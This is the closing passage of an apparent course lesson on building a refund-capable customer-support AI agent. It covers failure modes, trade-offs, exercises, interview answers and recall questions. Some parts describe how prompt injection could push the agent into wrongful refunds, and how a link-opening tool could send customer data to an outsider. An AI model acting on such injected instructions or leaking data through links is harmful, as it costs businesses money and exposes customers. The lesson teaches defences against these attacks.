| One customer sees another's booking | Owner checked in `refund`, not in the reads | Call every tool as C1 for C2's data |
| Solved rate high, second contacts high | "Solved" was the agent's own word | Count chats of the same customer within 7 days |
| Staff ignore the handover | It is a page of chat text | Watch one person take over three chats |
| Two refunds for one booking | Two servers, a check and a write apart | One transaction. Run two requests at once |
| The fuse blows and nobody knows | It returns "no" and calls no one | Blow it on purpose, on a test day |
| Tools grow to 25 | Each team adds one | Count uses per tool. Take away the ones nobody calls |

### Trade-offs

- **Fewer tools or more solved chats.** Every tool saves hours and adds a door. Add one when its hours are needed.
- **Code checks or a person.** Code answers at once and is wrong in the same way every time. A person sees the odd case and gets tired.
- **One agent for all, or one per topic.** One is simpler to run. Several have shorter prompts and fewer tools each, and need a router that can be wrong.

### Harder exercises

1. In `coach_desk`, wrong actions grow with success. At which number of chats does "+ refunds" break, and which limit is it? Which guess would you work on to move it?
2. Add a cap per customer to `Fuse`. A stranger uses three accounts: what is the worst day now?
3. `refund` answers "ask a person" under 24 hours. Let the agent offer a voucher instead. Write its line in the tool list, with loss, gate and fuse.
4. Write ten hostile chats for Fernway, each with the state of the database that counts as passing.

### Interview questions

**"Design a support agent that can issue refunds." How do you begin?**
With the numbers: chats a day, what they are about, who answers now, what a wrong refund costs. Then the tool list, reads before changes, with a gate for each. I name the worst day in dollars and the fuse that holds it. After that handover, evals and rollout. I would ask whether the first version needs refunds at all.

**How do you stop prompt injection from causing a refund?**
I assume that it gets through to the model. The refund tool takes only a booking id. The owner comes from the login, the amount from the booking, and a daily limit covers what I did not think of. The damage is then a refund that the customer could have had anyway.

**What do you measure?**
Solved: the right state in the database and no second contact within a week. Beside it the wrong actions, the hours of people, and how often customers ask for a person. I do not set a target for "never reached a person", because hiding the button improves it.

**Approval by a person, or checks in code?**
By loss and by volume. Small and frequent: code, with a cap. Large or impossible to undo: a person, who sees the exact action and its owner. In this lesson both cost about the same hours, so the waiting time and the tiredness of the person decide.

**The agent works in tests and fails with customers. Where do you look?**
At which chats the tests contain. Often they are friendly, complete and about one thing. I take 100 real chats in order, sort the failures, and check the step log for the first wrong value.

## Summary note

<summary-note></summary-note>

## Recall

<recall-set>
<recall-q id="r1">

A refund tool gets a booking id, an amount and a customer id from the model. What do you change, and where does each fact come from?

<div slot="answer">

Keep only the booking id. The customer comes from the login, the amount from the booking, and the permission from the rule and the daily limit, all in code.

</div>
</recall-q>
<recall-q id="r2">

Why is `open_link` left out, although it only reads?

<div slot="answer">

The model chooses the address, and an address can carry data to a stranger. A tool with a free destination is a way out.

</div>
</recall-q>
<recall-q id="r3">

"85% of chats never reach a person." Why is that not a success measure, and what is?

<div slot="answer">

It counts people who gave up. Measure solved problems: the right state in the database, and no second contact within a few days.

</div>
</recall-q>
</recall-set>

## Resources

<res-list ids="anthropic-building-effective-agents,nubank-support-agents-paper,tau-bench-paper,beurer-kellner-design-patterns-injection"></res-list>
